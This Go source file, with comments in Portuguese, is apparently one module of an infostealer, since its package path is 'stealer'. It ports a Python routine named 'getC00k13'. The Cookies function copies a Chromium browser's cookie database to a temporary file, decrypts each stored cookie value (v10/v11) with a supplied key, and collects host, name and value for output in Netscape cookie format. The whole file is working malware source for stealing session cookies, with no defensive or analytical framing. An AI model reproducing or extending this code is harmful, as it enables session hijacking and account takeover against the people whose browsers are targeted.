package browser

import (
	"database/sql"
	"os"
	"path/filepath"

	_ "modernc.org/sqlite"

	"stealer/internal/types"
)

// cookieExpires replica o valor literal "2597573456" usado em getC00k13.
const cookieExpires = 2597573456

// Cookies porta getC00k13(path, arg): copia <BasePath><NetworkSubpath>/Cookies
// para um DB temporário e lê host_key, name, encrypted_value, decifrando o
// valor (v10/v11). O formato de saída do Python é
// "{host}\tTRUE\t/\tFALSE\t2597573456\t{name}\t{value}".
func Cookies(b Browser, key []byte, c *types.Collector) {
	pathC := filepath.Join(b.BasePath, b.NetworkSubpath, "Cookies")
	st, err := os.Stat(pathC)
	if err != nil || st.Size() == 0 {
		return
	}

	tmp := randomTempDB()
	if err := copyFile(pathC, tmp); err != nil {
		return
	}
	defer os.Remove(tmp)

	db, err := sql.Open("sqlite", tmp)
	if err != nil {
		return
	}
	defer db.Close()

	rows, err := db.Query("SELECT host_key, name, encrypted_value FROM cookies")
	if err != nil {
		return
	}
	defer rows.Close()

	for rows.Next() {
		var host, name string
		var enc []byte
		if err := rows.Scan(&host, &name, &enc); err != nil {
			continue
		}
		if host == "" {
			continue
		}
		c.AddCookie(types.Cookie{
			Browser: b.Name,
			Profile: b.ProfileSubpath,
			Host:    host,
			Name:    name,
			Value:   decrypt(key, enc),
			Path:    "/",
			Expires: cookieExpires,
		})
	}
}
